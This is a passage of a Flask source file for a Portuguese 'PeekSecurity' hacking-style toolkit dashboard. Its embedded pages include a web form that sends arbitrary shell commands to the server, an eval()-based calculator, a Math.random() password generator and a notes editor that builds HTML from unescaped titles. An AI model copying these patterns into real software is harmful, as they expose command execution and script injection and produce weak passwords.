from flask import Flask, render_template_string, request, jsonify
import subprocess
import os
import signal
import shlex
import requests
import hashlib
import base64
import socket
import platform
import time

app = Flask(__name__)

# ------------------------------------------------------------
# DASHBOARD – 3 colunas fixas, estilo terminal hacker
# ------------------------------------------------------------
DASHBOARD_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=yes">
    <title>PeekSecurity – Terminal Toolkit</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            background: #0a0010;
            background-image: radial-gradient(rgba(168,85,247,0.1) 1px, transparent 1px);
            background-size: 40px 40px;
            color: #d8b4fe;
            font-family: 'Share Tech Mono', 'Courier New', monospace;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            padding: 1rem;
        }
        .terminal-bar {
            display: flex;
            justify-content: space-between;
            align-items: baseline;
            padding: 0.5rem 0 1rem 0;
            border-bottom: 1px solid #6b00c8;
            margin-bottom: 2rem;
            font-size: 0.85rem;
            flex-wrap: wrap;
        }
        .prompt { color: #a855f7; font-weight: bold; }
        .prompt::before { content: "┌─["; }
        .prompt::after { content: "]"; }
        .user { color: #c084fc; }
        .path { color: #6b00c8; }
        .time { font-family: monospace; color: #6b00c880; }
        .tool-grid {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 1.2rem;
            max-width: 750px;
            margin: 0 auto;
            width: 100%;
        }
        .tool-card {
            background: #110020aa;
            backdrop-filter: blur(2px);
            border: 1px solid #6b00c8;
            border-radius: 12px;
            padding: 1rem 0.5rem;
            text-align: center;
            transition: all 0.2s ease;
            text-decoration: none;
            color: #d8b4fe;
            display: flex;
            flex-direction: column;
            align-items: center;
            gap: 0.5rem;
        }
        .tool-card:hover { border-color: #a855f7; box-shadow: 0 0 12px #a855f780; transform: translateY(-2px); background: #1a0020cc; }
        .tool-icon { font-size: 1.8rem; filter: drop-shadow(0 0 4px #a855f7); }
        .tool-name { font-size: 0.85rem; font-weight: bold; letter-spacing: 1px; }
        .tool-desc { font-size: 0.6rem; color: #7c3aed88; }
        .footer {
            margin-top: auto;
            text-align: center;
            padding: 2rem 0 0.5rem;
            font-size: 0.65rem;
            color: #6b00c880;
            border-top: 1px solid #6b00c8;
            width: 100%;
            font-family: monospace;
        }
        .glitch { text-shadow: 0.05em 0 0 #a855f7, -0.05em -0.025em 0 #4ade80; animation: glitch 0.3s infinite; }
        @keyframes glitch {
            0% { text-shadow: 0.05em 0 0 #a855f7, -0.05em -0.025em 0 #4ade80; }
            100% { text-shadow: -0.05em 0.025em 0 #a855f7, 0.05em 0 0 #4ade80; }
        }
    </style>
</head>
<body>
    <div class="terminal-bar">
        <div class="prompt"><span class="user">peek@security</span>:<span class="path">~</span>$ <span style="color:#c084fc;">./toolkit --menu</span></div>
        <div class="time" id="liveTime"></div>
    </div>
    <div class="tool-grid">
        <a href="/exec" class="tool-card"><div class="tool-icon">⌨️</div><div class="tool-name">exec</div><div class="tool-desc">comandos termux</div></a>
        <a href="/notepad" class="tool-card"><div class="tool-icon">📓</div><div class="tool-name">notas</div><div class="tool-desc">cripto + split</div></a>
        <a href="/calculator" class="tool-card"><div class="tool-icon">🧮</div><div class="tool-name">calc</div><div class="tool-desc">aritmética</div></a>
        <a href="/password" class="tool-card"><div class="tool-icon">🔐</div><div class="tool-name">passgen</div><div class="tool-desc">senhas 64+</div></a>
        <a href="/linux-manager" class="tool-card"><div class="tool-icon">🐧</div><div class="tool-name">distros</div><div class="tool-desc">proot-distro</div></a>
        <a href="/kali-linux" class="tool-card"><div class="tool-icon">🐉</div><div class="tool-name">kali</div><div class="tool-desc">nethunter</div></a>
        <a href="/tunnels" class="tool-card"><div class="tool-icon">🔌</div><div class="tool-name">túneis</div><div class="tool-desc">ngrok/cf</div></a>
        <a href="/nmap" class="tool-card"><div class="tool-icon">🔍</div><div class="tool-name">nmap</div><div class="tool-desc">scanner</div></a>
        <a href="/sudo" class="tool-card"><div class="tool-icon">👑</div><div class="tool-name">root</div><div class="tool-desc">ps.sudo</div></a>
        <a href="/ipinfo" class="tool-card"><div class="tool-icon">🌐</div><div class="tool-name">geoip</div><div class="tool-desc">info ip</div></a>
        <a href="/pentest" class="tool-card"><div class="tool-icon">💣</div><div class="tool-name">pentest</div><div class="tool-desc">phish + payload</div></a>
        <a href="/thumbnails" class="tool-card"><div class="tool-icon">🎨</div><div class="tool-name">thumbnails</div><div class="tool-desc">criador de thumb</div></a>
        <a href="/dns" class="tool-card"><div class="tool-icon">🌍</div><div class="tool-name">dns/whois</div><div class="tool-desc">recon domínios</div></a>
        <a href="/hash" class="tool-card"><div class="tool-icon">#️⃣</div><div class="tool-name">hash tools</div><div class="tool-desc">md5/sha/verify</div></a>
        <a href="/encode" class="tool-card"><div class="tool-icon">🔄</div><div class="tool-name">encode/decode</div><div class="tool-desc">base64/hex/url</div></a>
        <a href="/sysmon" class="tool-card"><div class="tool-icon">📊</div><div class="tool-name">sysmon</div><div class="tool-desc">cpu/ram/proc</div></a>
        <a href="/cheatsheet" class="tool-card"><div class="tool-icon">📚</div><div class="tool-name">cheatsheet</div><div class="tool-desc">cmds + pentest</div></a>
    </div>
    <div class="footer">
        <span class="glitch">// PEEK SECURITY TOOLKIT v8.0 //</span> — rootless / offline-first
    </div>
    <script>
        function updateClock() {
            const now = new Date();
            const timeStr = now.toLocaleTimeString('pt-BR', {hour:'2-digit', minute:'2-digit', second:'2-digit'});
            document.getElementById('liveTime').innerText = timeStr;
        }
        updateClock();
        setInterval(updateClock, 1000);
    </script>
</body>
</html>
"""

# ------------------------------------------------------------
# EXECUTOR DE COMANDOS
# ------------------------------------------------------------
EXEC_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.EXEC — Terminal</title>
    <style>
        body { background: #0a0010; color: #d8b4fe; font-family: monospace; padding: 20px; max-width: 700px; margin: auto; }
        .card { background: #110020; border: 1px solid #6b00c8; border-radius: 24px; padding: 24px; margin-top: 20px; }
        input, button { width: 100%; padding: 12px; background: transparent; border: 1px solid #6b00c8; color: #d8b4fe; font-family: monospace; font-size: 1rem; margin-top: 10px; border-radius: 40px; }
        button { background: #6b00c820; cursor: pointer; }
        button:hover { background: #6b00c860; box-shadow: 0 0 12px #a855f7; }
        #saida { background: #00000066; padding: 16px; border-radius: 16px; margin-top: 20px; white-space: pre-wrap; }
        .back { display: inline-block; margin-top: 20px; color: #c084fc; text-decoration: none; }
        h1 { text-shadow: 0 0 6px #a855f7; }
    </style>
</head>
<body>
    <h1>⚡ EXECUTOR</h1>
    <div class="card">
        <input type="text" id="cmd" placeholder="Ex: termux-battery-status">
        <button onclick="executar()">▶ RODAR</button>
        <div id="saida">Resultado...</div>
    </div>
    <a href="/" class="back">← Dashboard</a>
    <script>
        async function executar() {
            const cmd = document.getElementById('cmd').value;
            const res = await fetch('/exec', { method: 'POST', headers: {'Content-Type':'application/json'}, body: JSON.stringify({comando: cmd}) });
            const data = await res.json();
            document.getElementById('saida').innerText = data.saida || data.erro;
        }
    </script>
</body>
</html>
"""

# ------------------------------------------------------------
# CALCULADORA
# ------------------------------------------------------------
CALC_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.Calc</title>
    <style>
        body { background: #0a0010; color: #d8b4fe; font-family: monospace; display: flex; justify-content: center; align-items: center; min-height: 100vh; padding: 20px; }
        .calculator { background: #110020; border: 1px solid #6b00c8; border-radius: 32px; padding: 20px; width: 100%; max-width: 320px; }
        #display { background: #00000066; border: 1px solid #6b00c8; border-radius: 20px; padding: 20px; font-size: 2rem; text-align: right; margin-bottom: 20px; min-height: 80px; }
        .buttons { display: grid; grid-template-columns: repeat(4, 1fr); gap: 12px; }
        button { background: #1e0030; border: 1px solid #6b00c8; color: #d8b4fe; font-size: 1.3rem; padding: 16px; border-radius: 24px; cursor: pointer; }
        button:active { transform: scale(0.95); }
        .operator { color: #a855f7; }
        .equal { background: #6b00c860; }
        .clear { color: #f87171; }
        .back-link { position: fixed; bottom: 20px; left: 20px; color: #6b00c880; text-decoration: none; }
    </style>
</head>
<body>
    <div class="calculator">
        <div id="display">0</div>
        <div class="buttons">
            <button class="clear" onclick="clearDisplay()">C</button>
            <button onclick="appendValue('/')">/</button><button onclick="appendValue('*')">*</button><button onclick="appendValue('-')">-</button>
            <button onclick="appendValue('7')">7</button><button onclick="appendValue('8')">8</button><button onclick="appendValue('9')">9</button>
            <button class="operator" onclick="appendValue('+')">+</button>
            <button onclick="appendValue('4')">4</button><button onclick="appendValue('5')">5</button><button onclick="appendValue('6')">6</button>
            <button class="equal" onclick="calculate()">=</button>
            <button onclick="appendValue('1')">1</button><button onclick="appendValue('2')">2</button><button onclick="appendValue('3')">3</button>
            <button onclick="appendValue('0')">0</button><button onclick="appendValue('.')">.</button><button onclick="backspace()">⌫</button>
        </div>
    </div>
    <a href="/" class="back-link">← Dashboard</a>
    <script>
        let display = document.getElementById('display');
        function appendValue(v) { if(display.innerText === '0' && v !== '.') display.innerText = ''; display.innerText += v; }
        function clearDisplay() { display.innerText = '0'; }
        function calculate() { try { let result = eval(display.innerText); display.innerText = result; } catch(e) { display.innerText = 'ERRO'; } }
        function backspace() { if(display.innerText.length === 1 || display.innerText === '0') display.innerText = '0'; else display.innerText = display.innerText.slice(0, -1); }
    </script>
</body>
</html>
"""

# ------------------------------------------------------------
# GERADOR DE SENHAS
# ------------------------------------------------------------
PASSWORD_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.PassGen</title>
    <style>
        body { background: #0a0010; color: #d8b4fe; font-family: monospace; display: flex; justify-content: center; align-items: center; min-height: 100vh; padding: 20px; }
        .container { background: #110020; border: 1px solid #6b00c8; border-radius: 32px; padding: 30px; width: 100%; max-width: 500px; }
        h1 { text-align: center; text-shadow: 0 0 8px #a855f7; }
        .password-box { background: #00000066; border: 1px solid #6b00c8; border-radius: 20px; padding: 15px; margin: 20px 0; font-size: 1.1rem; word-break: break-all; text-align: center; }
        .options { display: flex; flex-wrap: wrap; gap: 15px; margin-bottom: 20px; justify-content: space-between; }
        .option { display: flex; align-items: center; gap: 6px; font-size: 0.8rem; }
        input[type="number"] { background: transparent; border: 1px solid #6b00c8; color: #d8b4fe; padding: 5px; width: 60px; border-radius: 8px; }
        button { background: #6b00c820; border: 1px solid #6b00c8; color: #d8b4fe; padding: 10px; border-radius: 40px; cursor: pointer; width: 100%; margin-top: 10px; }
        button:hover { background: #6b00c860; box-shadow: 0 0 12px #a855f7; }
        .flex-row { display: flex; gap: 10px; }
        .back-link { display: block; text-align: center; margin-top: 20px; color: #6b00c880; text-decoration: none; }
    </style>
</head>
<body>
<div class="container">
    <h1>🔐 GERADOR</h1>
    <div class="password-box" id="passwordDisplay">Clique em Gerar</div>
    <div class="options">
        <div class="option"><input type="checkbox" id="uppercase" checked> A-Z</div>
        <div class="option"><input type="checkbox" id="lowercase" checked> a-z</div>
        <div class="option"><input type="checkbox" id="numbers" checked> 0-9</div>
        <div class="option"><input type="checkbox" id="symbols" checked> !@#$%&*</div>
        <div class="option">Tamanho: <input type="number" id="length" value="64" min="8" max="128"></div>
    </div>
    <div class="flex-row">
        <button onclick="generatePassword()">⚡ GERAR</button>
        <button class="copy-btn" onclick="copyPassword()">📋 COPIAR</button>
    </div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    function generatePassword() {
        const upper = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ';
        const lower = 'abcdefghijklmnopqrstuvwxyz';
        const digits = '0123456789';
        const symbols = '!@#$%&*?_-+=';
        let chars = '';
        if (document.getElementById('uppercase').checked) chars += upper;
        if (document.getElementById('lowercase').checked) chars += lower;
        if (document.getElementById('numbers').checked) chars += digits;
        if (document.getElementById('symbols').checked) chars += symbols;
        if (chars === '') { alert('Selecione pelo menos um tipo'); return; }
        let length = parseInt(document.getElementById('length').value);
        length = Math.min(128, Math.max(8, length));
        let password = '';
        for (let i = 0; i < length; i++) password += chars[Math.floor(Math.random() * chars.length)];
        document.getElementById('passwordDisplay').innerText = password;
    }
    function copyPassword() {
        const pwd = document.getElementById('passwordDisplay').innerText;
        if (pwd && pwd !== 'Clique em Gerar') { navigator.clipboard.writeText(pwd); alert('Copiada!'); }
        else alert('Gere uma senha primeiro');
    }
    window.onload = () => generatePassword();
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# BLOCO DE NOTAS CRIPTOGRAFADO (COMPLETO)
# ------------------------------------------------------------
NOTEPAD_HTML = r"""
<!DOCTYPE html>
<html lang="pt-BR">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>👾 PS.Notes — PeekSecurity</title>
<link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&family=Orbitron:wght@400;700;900&family=VT323&display=swap" rel="stylesheet">
<style>
  :root {
    --bg:        #0a0010;
    --bg2:       #0f0018;
    --panel:     #110020;
    --border:    #6b00c8;
    --border2:   #9b30ff;
    --glow:      #a855f7;
    --glow2:     #7c3aed;
    --text:      #d8b4fe;
    --text2:     #e9d5ff;
    --dim:       #7c3aed88;
    --accent:    #c084fc;
    --green:     #4ade80;
    --red:       #f87171;
    --scan:      rgba(168,85,247,0.04);
  }
  * { margin: 0; padding: 0; box-sizing: border-box; }
  body {
    background: var(--bg);
    color: var(--text);
    font-family: 'Share Tech Mono', monospace;
    min-height: 100vh;
    overflow-x: hidden;
  }
  body::before {
    content: '';
    position: fixed;
    inset: 0;
    background: repeating-linear-gradient(0deg, transparent, transparent 2px, var(--scan) 2px, var(--scan) 4px);
    pointer-events: none;
    z-index: 9999;
  }
  body::after {
    content: '';
    position: fixed;
    inset: 0;
    background: radial-gradient(ellipse at center, transparent 60%, #000000cc 100%);
    pointer-events: none;
    z-index: 9998;
  }
  header {
    display: flex;
    align-items: center;
    justify-content: space-between;
    padding: 12px 20px;
    border-bottom: 1px solid var(--border);
    background: var(--bg2);
    box-shadow: 0 0 20px #6b00c840;
    flex-wrap: wrap;
    gap: 10px;
  }
  .logo {
    font-family: 'Orbitron', monospace;
    font-weight: 900;
    font-size: 1.1rem;
    color: var(--accent);
    text-shadow: 0 0 12px var(--glow), 0 0 30px var(--glow2);
    letter-spacing: 2px;
  }
  .logo span { color: var(--glow); }
  .header-controls {
    display: flex;
    align-items: center;
    gap: 8px;
    flex-wrap: wrap;
  }
  .btn {
    font-family: 'Share Tech Mono', monospace;
    font-size: 0.75rem;
    padding: 5px 12px;
    border: 1px solid var(--border);
    background: transparent;
    color: var(--text);
    cursor: pointer;
    transition: all 0.15s;
    letter-spacing: 1px;
  }
  .btn:hover { border-color: var(--glow); color: #fff; text-shadow: 0 0 8px var(--glow); box-shadow: 0 0 12px #7c3aed40; }
  .btn:active { transform: scale(0.97); }
  .btn-primary { border-color: var(--glow); color: var(--accent); }
  .btn-primary:hover { background: #6b00c820; box-shadow: 0 0 16px var(--glow); }
  .btn-danger { border-color: var(--red); color: var(--red); }
  .btn-danger:hover { box-shadow: 0 0 12px #f8717140; background: #f8717110; }
  .btn-success { border-color: var(--green); color: var(--green); }
  .btn-success:hover { box-shadow: 0 0 12px #4ade8040; background: #4ade8010; }
  .statusbar {
    display: flex;
    align-items: center;
    gap: 16px;
    padding: 4px 20px;
    font-size: 0.65rem;
    color: var(--dim);
    border-bottom: 1px solid #6b00c830;
    background: #0a001088;
    flex-wrap: wrap;
  }
  .statusbar span { display: flex; align-items: center; gap: 4px; }
  .dot { width: 6px; height: 6px; border-radius: 50%; background: var(--green); box-shadow: 0 0 6px var(--green); animation: blink 1.5s infinite; }
  @keyframes blink { 0%,100%{opacity:1} 50%{opacity:0.3} }
  #workspace {
    display: flex;
    gap: 0;
    height: calc(100vh - 90px);
    overflow: hidden;
  }
  .panel {
    display: flex;
    flex-direction: column;
    flex: 1;
    min-width: 0;
    border-right: 1px solid #6b00c840;
    position: relative;
    transition: flex 0.3s ease;
  }
  .panel:last-child { border-right: none; }
  .panel-titlebar {
    display: flex;
    align-items: center;
    justify-content: space-between;
    padding: 6px 12px;
    background: var(--bg2);
    border-bottom: 1px solid var(--border);
    box-shadow: 0 2px 12px #6b00c820;
    gap: 8px;
  }
  .panel-dots { display: flex; gap: 5px; }
  .panel-dot { width: 8px; height: 8px; border-radius: 50%; cursor: pointer; transition: transform 0.15s; }
  .panel-dot:hover { transform: scale(1.3); }
  .dot-close { background: #f87171; box-shadow: 0 0 6px #f87171; }
  .dot-min   { background: #fbbf24; box-shadow: 0 0 6px #fbbf24; }
  .dot-max   { background: #4ade80; box-shadow: 0 0 6px #4ade80; }
  .panel-title-input {
    flex: 1;
    background: transparent;
    border: none;
    border-bottom: 1px solid #6b00c850;
    color: var(--accent);
    font-family: monospace;
    font-size: 0.75rem;
    padding: 2px 6px;
    outline: none;
    min-width: 80px;
  }
  .panel-title-input:focus { border-color: var(--glow); text-shadow: 0 0 6px var(--glow); }
  .panel-meta { font-size: 0.6rem; color: var(--dim); display: flex; gap: 8px; }
  .panel-toolbar {
    display: flex;
    align-items: center;
    gap: 4px;
    padding: 5px 10px;
    background: #0f001a;
    border-bottom: 1px solid #6b00c825;
    flex-wrap: wrap;
  }
  .tool-sep { width: 1px; height: 16px; background: var(--border); margin: 0 2px; opacity: 0.5; }
  .lang-select {
    font-family: monospace;
    font-size: 0.65rem;
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text);
    padding: 3px 6px;
    cursor: pointer;
  }
  .editor-wrap {
    flex: 1;
    display: flex;
    overflow: hidden;
    position: relative;
  }
  .line-numbers {
    width: 42px;
    padding: 14px 0;
    background: #0a0015;
    border-right: 1px solid #6b00c820;
    text-align: right;
    font-size: 0.72rem;
    color: #6b00c880;
    line-height: 1.6;
    user-select: none;
    overflow: hidden;
    flex-shrink: 0;
  }
  .line-numbers div { padding-right: 8px; }
  .editor-textarea {
    flex: 1;
    background: transparent;
    border: none;
    color: var(--text2);
    font-family: 'Share Tech Mono', monospace;
    font-size: 0.82rem;
    line-height: 1.6;
    padding: 14px;
    resize: none;
    outline: none;
    overflow-y: auto;
    tab-size: 2;
    white-space: pre;
    scrollbar-width: thin;
    caret-color: var(--glow);
  }
  .editor-textarea::selection { background: #6b00c840; }
  .editor-textarea:focus { box-shadow: inset 2px 0 0 var(--glow2); }
  .editor-wrap::before {
    content: '';
    position: absolute;
    top: 0; left: 0; right: 0; height: 1px;
    background: linear-gradient(90deg, transparent, var(--glow2), transparent);
    animation: scan-line 4s linear infinite;
    pointer-events: none;
    z-index: 10;
    opacity: 0.5;
  }
  @keyframes scan-line {
    0%   { top: 0;    opacity: 0.7; }
    100% { top: 100%; opacity: 0; }
  }
  .panel-footer {
    display: flex;
    align-items: center;
    justify-content: space-between;
    padding: 4px 12px;
    font-size: 0.6rem;
    color: #6b00c870;
    background: var(--bg2);
    border-top: 1px solid #6b00c830;
    gap: 8px;
    flex-wrap: wrap;
  }
  .panel-footer .cursor-pos { color: var(--accent); }
  .divider {
    width: 5px;
    background: var(--border);
    cursor: col-resize;
    flex-shrink: 0;
    position: relative;
    transition: background 0.2s;
    display: none;
    box-shadow: 0 0 8px var(--glow2);
  }
  .divider:hover, .divider.dragging { background: var(--glow); box-shadow: 0 0 16px var(--glow); }
  .divider::after {
    content: '⋮';
    position: absolute;
    top: 50%; left: 50%;
    transform: translate(-50%, -50%);
    color: var(--glow);
    font-size: 1rem;
    pointer-events: none;
  }
  #toast {
    position: fixed;
    bottom: 20px; right: 20px;
    background: var(--bg2);
    border: 1px solid var(--glow);
    color: var(--accent);
    padding: 8px 16px;
    border-radius: 8px;
    opacity: 0;
    transition: 0.3s;
    pointer-events: none;
    z-index: 9997;
    font-family: monospace;
  }
  #toast.show { opacity: 1; }
  .modal {
    position: fixed;
    inset: 0;
    background: #000000cc;
    backdrop-filter: blur(4px);
    display: none;
    align-items: center;
    justify-content: center;
    z-index: 10000;
  }
  .modal.open { display: flex; }
  .modal-content {
    background: var(--bg2);
    border: 1px solid var(--border2);
    padding: 24px;
    min-width: 320px;
    max-width: 90vw;
    box-shadow: 0 0 40px var(--glow2);
  }
  .modal-content h2 {
    font-family: 'Orbitron', monospace;
    color: var(--accent);
    margin-bottom: 16px;
  }
  .modal-list { list-style: none; max-height: 200px; overflow-y: auto; margin: 16px 0; }
  .modal-list li { padding: 8px; border-bottom: 1px solid #6b00c830; cursor: pointer; display: flex; justify-content: space-between; }
  .modal-list li:hover { background: #6b00c820; }
  .modal-actions { display: flex; gap: 8px; justify-content: flex-end; }
  .corner-decor {
    position: fixed;
    bottom: 10px; left: 16px;
    font-family: 'VT323', monospace;
    font-size: 1rem;
    color: #6b00c840;
    pointer-events: none;
  }
</style>
</head>
<body>
<header>
  <div class="logo">👾 PS.<span>NOTES</span></div>
  <div class="header-controls">
    <button class="btn btn-primary" onclick="toggleSplit()">⫿ SPLIT</button>
    <button class="btn btn-success" onclick="openSaveModal()">💾 NOTAS</button>
    <button class="btn" onclick="saveCurrentNote()">SALVAR</button>
    <button class="btn btn-danger" onclick="clearActive()">LIMPAR</button>
    <button class="btn" onclick="exportNote()">⬇ EXPORT</button>
    <button class="btn" onclick="encryptCurrent()">🔒 CRIPTO</button>
    <button class="btn" onclick="decryptCurrent()">🔓 DECRIPTO</button>
  </div>
</header>
<div class="statusbar">
  <span><i class="dot"></i> ONLINE</span>
  <span id="sb-time">--:--:--</span>
  <span>PS.NOTES v3.0</span>
  <span id="sb-notes-count">0 NOTAS</span>
  <span id="sb-active-panel">PAINEL: A</span>
</div>
<div id="workspace">
  <div class="panel" id="panel-a">
    <div class="panel-titlebar">
      <div class="panel-dots"><div class="panel-dot dot-close" onclick="closePanel('a')"></div><div class="panel-dot dot-min"></div><div class="panel-dot dot-max"></div></div>
      <input class="panel-title-input" id="title-a" type="text" value="nota_01.txt" />
      <div class="panel-meta"><span id="chars-a">0 chars</span><span id="lines-a">1 ln</span></div>
    </div>
    <div class="panel-toolbar">
      <button class="btn" onclick="insertSnippet('a','#!/bin/bash\\n\\n')">#!/bin/bash</button>
      <button class="btn" onclick="insertSnippet('a','# TODO: \\n')">TODO</button>
      <button class="btn" onclick="insertSnippet('a','echo \"\"\\n')">echo</button>
      <div class="tool-sep"></div>
      <select class="lang-select" id="lang-a" onchange="updateLang('a')">
        <option value="txt">texto</option><option value="sh">bash</option><option value="py">python</option><option value="js">javascript</option>
      </select>
      <button class="btn" onclick="copyPanel('a')">📋 COPIAR</button>
    </div>
    <div class="editor-wrap" onclick="setActive('a')">
      <div class="line-numbers" id="lnum-a"></div>
      <textarea class="editor-textarea" id="editor-a" oninput="onEdit('a')" onscroll="syncScroll('a')" onclick="setActive('a')" onkeydown="handleTab(event,'a')"></textarea>
    </div>
    <div class="panel-footer">
      <span id="lang-label-a">LANG: TEXTO</span>
      <span class="cursor-pos" id="cursor-a">LN 1, COL 1</span>
      <span id="size-a">0 B</span>
    </div>
  </div>
  <div class="divider" id="divider" onmousedown="startDrag(event)"></div>
  <div class="panel" id="panel-b" style="display:none">
    <div class="panel-titlebar">
      <div class="panel-dots"><div class="panel-dot dot-close" onclick="closePanel('b')"></div><div class="panel-dot dot-min"></div><div class="panel-dot dot-max"></div></div>
      <input class="panel-title-input" id="title-b" type="text" value="nota_02.txt" />
      <div class="panel-meta"><span id="chars-b">0 chars</span><span id="lines-b">1 ln</span></div>
    </div>
    <div class="panel-toolbar">
      <button class="btn" onclick="insertSnippet('b','#!/bin/bash\\n\\n')">#!/bin/bash</button>
      <button class="btn" onclick="insertSnippet('b','# TODO: \\n')">TODO</button>
      <button class="btn" onclick="insertSnippet('b','echo \"\"\\n')">echo</button>
      <div class="tool-sep"></div>
      <select class="lang-select" id="lang-b" onchange="updateLang('b')">
        <option value="txt">texto</option><option value="sh">bash</option><option value="py">python</option>
      </select>
      <button class="btn" onclick="copyPanel('b')">📋 COPIAR</button>
    </div>
    <div class="editor-wrap" onclick="setActive('b')">
      <div class="line-numbers" id="lnum-b"></div>
      <textarea class="editor-textarea" id="editor-b" oninput="onEdit('b')" onscroll="syncScroll('b')" onclick="setActive('b')" onkeydown="handleTab(event,'b')"></textarea>
    </div>
    <div class="panel-footer">
      <span id="lang-label-b">LANG: TEXTO</span>
      <span class="cursor-pos" id="cursor-b">LN 1, COL 1</span>
      <span id="size-b">0 B</span>
    </div>
  </div>
</div>
<div id="toast"></div>
<div class="corner-decor">PSECURITY // NOTES CRYPTO // 2026</div>
<div id="modal-notes" class="modal">
  <div class="modal-content">
    <h2>💾 NOTAS SALVAS</h2>
    <ul class="modal-list" id="notes-list"></ul>
    <div class="modal-actions"><button class="btn btn-primary" onclick="saveCurrentNote(); closeModal('modal-notes')">SALVAR ATUAL</button><button class="btn btn-danger" onclick="closeModal('modal-notes')">FECHAR</button></div>
  </div>
</div>
<script>
  // ---------- ESTADO GLOBAL ----------
  let splitMode = false;
  let activePanel = 'a';
  let notes = JSON.parse(localStorage.getItem('ps_notes') || '{}');
  let dragging = false;

  // ---------- FUNÇÕES AUXILIARES ----------
  function toast(msg) {
    const t = document.getElementById('toast');
    t.innerText = msg;
    t.classList.add('show');
    clearTimeout(t._t);
    t._t = setTimeout(() => t.classList.remove('show'), 2500);
  }

  function setActive(p) {
    activePanel = p;
    document.getElementById('sb-active-panel').innerText = 'PAINEL: ' + p.toUpperCase();
    document.querySelectorAll('.panel').forEach(el => el.style.outline = 'none');
    document.getElementById('panel-' + p).style.outline = '1px solid #6b00c880';
  }

  function updateLineNumbers(p) {
    const ta = document.getElementById('editor-' + p);
    const val = ta.value;
    const lines = val ? val.split('\n').length : 1;
    let html = '';
    for (let i = 1; i <= lines; i++) html += '<div>' + i + '</div>';
    document.getElementById('lnum-' + p).innerHTML = html;
    if (!ta._placeholder) {
      document.getElementById('lines-' + p).innerText = lines + ' ln';
      document.getElementById('chars-' + p).innerText = ta.value.length + ' chars';
      const bytes = new Blob([ta.value]).size;
      document.getElementById('size-' + p).innerText = bytes < 1024 ? bytes + ' B' : (bytes/1024).toFixed(1) + ' KB';
    }
  }

  function updateCursor(p) {
    const ta = document.getElementById('editor-' + p);
    if (ta._placeholder) return;
    const val = ta.value.substring(0, ta.selectionStart);
    const ln = val.split('\n').length;
    const col = val.split('\n').pop().length + 1;
    document.getElementById('cursor-' + p).innerText = 'LN ' + ln + ', COL ' + col;
  }

  function onEdit(p) {
    updateLineNumbers(p);
    updateCursor(p);
    autosaveDraft(p);
  }

  function syncScroll(p) {
    const ta = document.getElementById('editor-' + p);
    document.getElementById('lnum-' + p).scrollTop = ta.scrollTop;
  }

  function handleTab(e, p) {
    if (e.key === 'Tab') {
      e.preventDefault();
      const ta = document.getElementById('editor-' + p);
      const start = ta.selectionStart;
      ta.value = ta.value.substring(0, start) + '  ' + ta.value.substring(ta.selectionEnd);
      ta.selectionStart = ta.selectionEnd = start + 2;
      onEdit(p);
    }
  }

  function insertSnippet(p, text) {
    const ta = document.getElementById('editor-' + p);
    const start = ta.selectionStart;
    const realText = text.replace(/\\n/g, '\n');
    ta.value = ta.value.substring(0, start) + realText + ta.value.substring(ta.selectionEnd);
    ta.selectionStart = ta.selectionEnd = start + realText.length;
    onEdit(p);
  }

  function updateLang(p) {
    const lang = document.getElementById('lang-' + p).value.toUpperCase();
    document.getElementById('lang-label-' + p).innerText = 'LANG: ' + lang;
  }

  function copyPanel(p) {
    const ta = document.getElementById('editor-' + p);
    if (ta.value && !ta._placeholder) {
      navigator.clipboard.writeText(ta.value);
      toast('COPIADO');
    } else toast('VAZIO');
  }

  function autosaveDraft(p) {
    const ta = document.getElementById('editor-' + p);
    if (ta._placeholder) return;
    notes['__draft_' + p] = { text: ta.value, lang: document.getElementById('lang-' + p).value, ts: Date.now() };
    localStorage.setItem('ps_notes', JSON.stringify(notes));
  }

  function restoreDrafts() {
    ['a','b'].forEach(p => {
      if (notes['__draft_' + p]) {
        const draft = notes['__draft_' + p];
        const ta = document.getElementById('editor-' + p);
        ta.value = draft.text;
        document.getElementById('lang-' + p).value = draft.lang || 'txt';
        updateLang(p);
        onEdit(p);
      }
    });
  }

  function updateNotesCount() {
    const real = Object.keys(notes).filter(k => !k.startsWith('__draft_')).length;
    document.getElementById('sb-notes-count').innerText = real + ' NOTAS';
  }

  function renderModalList() {
    const ul = document.getElementById('notes-list');
    const keys = Object.keys(notes).filter(k => !k.startsWith('__draft_'));
    if (!keys.length) {
      ul.innerHTML = '<li>NENHUMA NOTA</li>';
      return;
    }
    ul.innerHTML = keys.map(k => {
      const esc = k.replace(/'/g, "\\'");
      return '<li onclick="loadNote(\'' + esc + '\')"><span>' + k + '</span><span class="del-note" onclick="event.stopPropagation(); deleteNote(\'' + esc + '\')">✕</span></li>';
    }).join('');
  }

  function openSaveModal() { renderModalList(); closeModal('modal-notes'); document.getElementById('modal-notes').classList.add('open'); }
  function closeModal(id) { document.getElementById(id).classList.remove('open'); }

  function saveCurrentNote() {
    const p = activePanel;
    const ta = document.getElementById('editor-' + p);
    if (ta._placeholder || !ta.value.trim()) { toast('NADA PARA SALVAR'); return; }
    const title = document.getElementById('title-' + p).value.trim() || 'nota_' + Date.now();
    notes[title] = { text: ta.value, lang: document.getElementById('lang-' + p).value, ts: Date.now() };
    localStorage.setItem('ps_notes', JSON.stringify(notes));
    updateNotesCount();
    toast('SALVO: ' + title);
  }

  function loadNote(key) {
    const note = notes[key];
    if (!note) return;
    const p = activePanel;
    const ta = document.getElementById('editor-' + p);
    ta.value = note.text;
